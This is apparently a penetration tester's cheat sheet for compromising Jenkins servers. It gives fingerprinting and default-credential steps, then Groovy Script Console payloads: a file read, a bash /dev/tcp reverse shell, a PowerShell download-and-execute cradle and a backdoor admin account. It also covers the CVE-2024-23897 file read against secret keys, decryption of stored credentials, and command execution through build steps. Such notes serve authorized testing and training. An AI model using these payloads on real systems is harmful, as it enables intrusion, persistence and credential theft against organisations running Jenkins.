| 8080/8443 | Alt-HTTP | Tomcat (/manager) · Jenkins (/manage → Script Console = RCE) · Weblogic · check X-Jenkins header |
| --------- | -------- | ------------------------------------------------------------------------------------------------ |


 1. Identify Jenkins + exact version 
	- [ ] `curl -s  http://<IP>:8080/ | grep -i jenkins`
	- [ ] `curl -sI http://<IP>:8080/ | grep -i "X-Jenkins"`     
	      `# → X-Jenkins: 2.441`
	- [ ] `curl -s  http://<IP>:8080/login | head`               
	      `# login form? or open dashboard?`

2. Auth checks (fast, high value) 
	- [ ] /dashboard/ or /manage loads with NO login  → unauthenticated
	- [ ] Try defaults: admin:admin, admin:password, jenkins:jenkins, root:root
	- [ ] Reuse ANY creds you found elsewhere (web.config, SMB, descriptions)

3. THE money endpoint — Script Console (needs admin)
	`Browse:  http://<IP>:8080/manage   →  "Script Console"`
	`Direct:  http://<IP>:8080/script`
	`Other useful admin pages: /systemInfo  /asynchPeople  /credentials  /computer/(master)/`

	```
	// Prove RCE quickly (read a file / run a command):
	println "id".execute().text
	println new File("/etc/passwd").text
	
	// Linux reverse shell (paste into Script Console, then Run):
	r = Runtime.getRuntime()
	p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/<LHOST>/4444;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
	p.waitFor()
	
	// Windows Jenkins — pull a PowerShell cradle:
	"powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/rev.ps1')".execute()
	
	// Create a backdoor admin account (persistence), then log in normally:
	import jenkins.model.*
	import hudson.security.*
	def r = Jenkins.instance.securityRealm
	r.createAccount("svc_backup", "P@ssw0rd123!")
	Jenkins.instance.save()
	```

4. Jenkins CLI — file read & legacy RCE paths 
	Download the CLI that matches the server:
	- [ ] `wget http://<IP>:8080/jnlpJars/jenkins-cli.jar`
	Authed use (modern Jenkins wants an API token, not the password):
	- [ ] `java -jar jenkins-cli.jar -s http://<IP>:8080/ -auth admin:<API_TOKEN> help`
	CVE-2024-23897 — CLI arbitrary file read (Jenkins ≤ 2.441 / LTS ≤ 2.426.2):
	`The CLI's "@<file>" argument syntax reads local server files.`
	- [ ] `java -jar jenkins-cli.jar -s http://<IP>:8080/ help "@<file>"`
		Target the juicy files:
			`/var/lib/jenkins/secrets/initialAdminPassword`
			`/var/lib/jenkins/credentials.xml`
			`/var/lib/jenkins/secrets/master.key`
			`/var/lib/jenkins/secrets/hudson.util.Secret`
	 (Unauthenticated = first 3 lines of the file; with any valid creds = full read.)
	- [ ] `https://github.com/hoto/jenkins-credentials-decryptor`

5. Loot Jenkins — credentials for the NEXT machine
	 After ANY shell on the Jenkins host:
	- [ ] `cat $JENKINS_HOME/credentials.xml                       # encrypted blobs`
	- [ ] `cat $JENKINS_HOME/secrets/hudson.util.Secret`
	- [ ] `cat $JENKINS_HOME/secrets/master.key`
	- [ ] `cat $JENKINS_HOME/users/*/config.xml                    # user password hashes`
	Decrypt credentials.xml (public tool: jenkins-credentials-decryptor):
		`python3 jenkins_credentials_decryptor.py \`
		    `-m $JENKINS_HOME/secrets/master.key \`
		    `-s $JENKINS_HOME/secrets/hudson.util.Secret \`
		    `-c $JENKINS_HOME/credentials.xml`

6. If you can edit a job but not the console 
	Jenkins → a job → Configure → Build Steps → "Execute shell" → Run build
	→ your command runs as the Jenkins service account.
